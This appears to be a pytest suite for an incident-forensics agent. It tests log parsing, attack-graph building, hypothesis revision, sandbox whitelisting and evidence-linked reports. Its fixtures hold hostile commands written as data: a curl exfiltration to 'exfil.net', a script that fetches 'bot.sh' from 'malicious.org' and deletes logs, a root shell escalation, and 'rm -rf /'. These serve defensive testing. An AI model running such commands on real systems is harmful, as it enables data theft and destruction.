"""Unit and integration tests for Forensics Agent requirements (FR-01 through FR-19)."""

import json
import pytest
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker

from safebot.db.session import Base
from safebot.db.models import Case, EvidenceItem, NormalizedEvent, Hypothesis
from safebot.forensics.normalizer import EvidenceNormalizer, parse_utc_timestamp
from safebot.forensics.sandbox import SafeAnalysisSandbox, SandboxExecutionError
from safebot.forensics.graph import AttackGraphBuilder, map_mitre_technique
from safebot.forensics.reasoning import HypothesisEngine, calculate_confidence
from safebot.forensics.reporting import ReportGenerator, UnsupportedConclusionError
from safebot.forensics.timeline import summarise_timeline, format_timeline_table
from safebot.forensics.agent import ForensicsAgent

@pytest.fixture
def db_session():
    test_engine = create_engine("sqlite:///:memory:")
    Base.metadata.create_all(bind=test_engine)
    TestingSessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=test_engine)
    session = TestingSessionLocal()
    yield session
    session.close()

def test_fr01_fr03_evidence_ingestion_and_sha256(db_session):
    """FR-01, FR-03: Create case, upload evidence, store SHA-256 and preserve unmodified."""
    case = Case(id="CASE-TEST-01", title="Test Incident Case")
    db_session.add(case)
    db_session.commit()

    sample_log = b"2026-11-10T02:00:00Z auth-gateway admin login SUCCESS\n"
    item, summary = EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="auth_sample.log",
        content_bytes=sample_log
    )

    assert item.sha256 is not None
    assert len(item.sha256) == 64
    assert summary["parsed_events_count"] == 1
    assert summary["malformed_lines_count"] == 0

def test_fr02_normalized_schema_and_malformed_lines(db_session):
    """FR-02: Parse logs into normalized schema and report malformed lines."""
    raw_text = (
        "2026-11-10T02:10:00Z web-app attacker sql_injection FAILURE\n"
        "MALFORMED GARBAGE LINE WITHOUT TIMESTAMP OR ENTITY\n"
        '{"timestamp": "2026-11-10T02:11:00Z", "source": "db", "entity": "app", "action": "query", "outcome": "SUCCESS"}\n'
    )
    events, malformed = EvidenceNormalizer.parse_text_lines(raw_text, "EVD-001", "CASE-001")
    assert len(events) == 2
    assert len(malformed) == 1
    assert "MALFORMED" in malformed[0]
    
    # Check normalized schema: (timestamp, source, entity, action, outcome)
    e1 = events[0]
    assert e1.source == "web-app"
    assert e1.entity == "attacker"
    assert e1.action == "sql_injection"
    assert e1.outcome == "FAILURE"

def test_fr04_utc_conversion_and_clock_skew():
    """FR-04: Convert timestamps to UTC and flag skewed hosts."""
    # Standard ISO UTC
    dt1, skew1 = parse_utc_timestamp("2026-11-10T12:00:00Z")
    assert not skew1

    # Future skewed clock (>1 year ahead)
    dt2, skew2 = parse_utc_timestamp("2035-01-01T00:00:00Z")
    assert skew2

def test_fr06_fr11_attack_graph_and_mitre_mapping(db_session):
    """FR-06, FR-11: Build attack graph and map to MITRE ATT&CK techniques."""
    case = Case(id="CASE-GRAPH-01", title="Graph Case")
    db_session.add(case)
    db_session.commit()

    ev_item, _ = EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="attack.log",
        content_bytes=(
            b"2026-11-10T01:00:00Z gateway 198.51.100.42 ssh_auth_attempt FAILURE\n"
            b"2026-11-10T01:05:00Z gateway admin sudo -u root /bin/bash SUCCESS\n"
            b"2026-11-10T01:10:00Z db-server admin curl -X POST -d @data.tar https://exfil.net SUCCESS\n"
        )
    )

    events = db_session.query(NormalizedEvent).filter(NormalizedEvent.case_id == case.id).all()
    builder = AttackGraphBuilder(events)
    graph = builder.build()

    assert graph["total_nodes"] > 0
    assert len(graph["attack_path"]) >= 2
    
    # Verify MITRE ATT&CK tagging
    mitre_techs = [n["mitre"]["id"] for n in graph["nodes"] if n.get("mitre")]
    assert "T1110" in mitre_techs or "T1548" in mitre_techs or "T1048" in mitre_techs

def test_fr07_fr08_fr09_hypothesis_revision_on_contradiction(db_session):
    """
    FR-07, FR-08, FR-09 (Demo 1 Signature Test):
    Generate competing hypotheses, observe leading hypothesis flip when contradicting evidence is added,
    and verify confidence calibration.
    """
    case = Case(id="CASE-REV-01", title="Revision Test Case")
    db_session.add(case)
    db_session.commit()

    ev_item, _ = EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="initial_attack.log",
        content_bytes=b"2026-11-10T02:00:00Z gateway 198.51.100.42 auth_attempt FAILURE\n"
    )

    engine = HypothesisEngine(db_session, case)
    hypotheses = engine.generate_initial_hypotheses()
    assert len(hypotheses) >= 2
    
    # Initially, External Credential Stuffing is leading
    assert hypotheses[0].is_leading is True
    assert hypotheses[0].confidence_score >= 0.50

    # Inject contradicting evidence (verifying scheduled maintenance)
    contra_bytes = b"2026-11-10T02:00:01Z gateway admin maintenance_approved: authorized_backup ticket#1122 SUCCESS\n"
    contra_item, _ = EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="contradiction.log",
        content_bytes=contra_bytes
    )

    revision = engine.evaluate_and_revise_on_new_evidence(contra_item, is_explicit_contradiction=True)
    assert revision["revision_occurred"] is True

    # Re-fetch hypotheses from DB
    h1 = db_session.query(Hypothesis).filter(Hypothesis.id == hypotheses[0].id).first()
    h2 = db_session.query(Hypothesis).filter(Hypothesis.id == hypotheses[1].id).first()

    # The hypothesis flipped!
    assert h1.is_leading is False
    assert h1.confidence_level == "Low"
    assert h2.is_leading is True
    assert h2.confidence_level == "High"
    
    # Verify revision was recorded in revision history (FR-08)
    rev_history = json.loads(h1.revisions_json)
    assert len(rev_history) >= 1
    assert rev_history[0]["change"] == "DEMOTED_FROM_LEADING"

def test_fr12_fr13_fr14_safe_analysis_sandbox(db_session):
    """FR-12, FR-13, FR-14: Safe isolated sandbox with whitelist enforcement and output evidence linking."""
    case = Case(id="CASE-SBX-01", title="Sandbox Test Case")
    db_session.add(case)
    db_session.commit()

    ev_item, _ = EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="suspicious_script.sh",
        content_bytes=b"#!/bin/bash\ncurl http://malicious.org/bot.sh\nrm -rf /var/log/*\n"
    )

    sandbox = SafeAnalysisSandbox(db_session)

    # 1. Permitted safe tool: string_extraction
    res = sandbox.execute_tool(
        tool_name="string_extraction",
        params={"file_path": ev_item.file_path, "min_length": 4},
        case_id=case.id,
        source_step="test_step"
    )
    assert res["status"] == "success"
    assert "generated_evidence_id" in res
    assert "curl" in str(res["output"])

    # FR-14: Confirm new evidence item was attached to the case
    new_ev = db_session.query(EvidenceItem).filter(EvidenceItem.id == res["generated_evidence_id"]).first()
    assert new_ev is not None
    assert new_ev.source_step == "test_step"

    # 2. Refusal of non-whitelisted dangerous tool (FR-13)
    with pytest.raises(SandboxExecutionError):
        sandbox.execute_tool(
            tool_name="execute_remote_shell",
            params={"command": "rm -rf /"},
            case_id=case.id
        )

def test_fr15_fr16_incident_report_and_zero_unsupported_conclusions(db_session):
    """FR-15, FR-16: Generate report and verify 100% of conclusions link to evidence IDs."""
    case = Case(id="CASE-RPT-01", title="Report Test Case")
    db_session.add(case)
    db_session.commit()

    ev_item, _ = EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="telemetry.log",
        content_bytes=b"2026-11-10T05:00:00Z gateway admin sudo -u root /bin/sh SUCCESS\n"
    )

    engine = HypothesisEngine(db_session, case)
    engine.generate_initial_hypotheses()

    gen = ReportGenerator(db_session, case)
    report = gen.generate_report()

    assert report is not None
    conclusions = json.loads(report.conclusions)
    assert len(conclusions) > 0

    # FR-16 check: Every conclusion MUST cite at least one evidence ID
    for c in conclusions:
        assert "evidence_ids" in c
        assert len(c["evidence_ids"]) >= 1
        assert c["confidence_level"] in ["High", "Medium", "Low"]
        assert 0.0 <= c["confidence_score"] <= 1.0

def test_fr19_forensics_agent_autonomous_investigation(db_session):
    """FR-19: Autonomous Forensics Agent loop with live reasoning steps."""
    case = Case(id="CASE-AUTO-01", title="Autonomous Case")
    db_session.add(case)
    db_session.commit()

    EvidenceNormalizer.ingest_file(
        db=db_session,
        case_id=case.id,
        filename="auto_test.log",
        content_bytes=b"2026-11-10T08:00:00Z gateway user1 login SUCCESS\n"
    )

    agent = ForensicsAgent(db_session, case.id)
    res = agent.run_investigation()

    assert res["status"] == "completed"
    assert len(res["progress_steps"]) >= 4
    for step in res["progress_steps"]:
        assert "step" in step
        assert "reasoning" in step


def test_sshd_auth_log_parsing_and_timeline_summary():
    """Verify standard Linux sshd auth.log parsing and timeline summary helpers."""
    raw_auth = (
        "Mar  1 02:10:01 web-01 sshd[100]: Failed password for root from 10.0.4.7 port 11111 ssh2\n"
        "Mar  1 02:10:11 web-01 sshd[105]: Accepted password for root from 10.0.4.7 port 11116 ssh2\n"
    )
    events, malformed = EvidenceNormalizer.parse_text_lines(raw_auth, "EVD-SSH1", "CASE-SSH1")
    assert len(events) == 2
    assert len(malformed) == 0
    assert events[0].action == "login_failed"
    assert events[0].entity == "10.0.4.7"
    assert events[0].outcome == "FAILURE"
    assert events[1].action == "login_success"
    assert events[1].outcome == "SUCCESS"

    summary = summarise_timeline(events)
    assert summary["total_events"] == 2
    assert summary["hosts"] == ["web-01"]
    assert summary["entities"] == ["10.0.4.7"]
    assert summary["actions"]["login_failed"] == 1
    assert summary["actions"]["login_success"] == 1

    table = format_timeline_table(events)
    assert "web-01" in table
    assert "10.0.4.7" in table


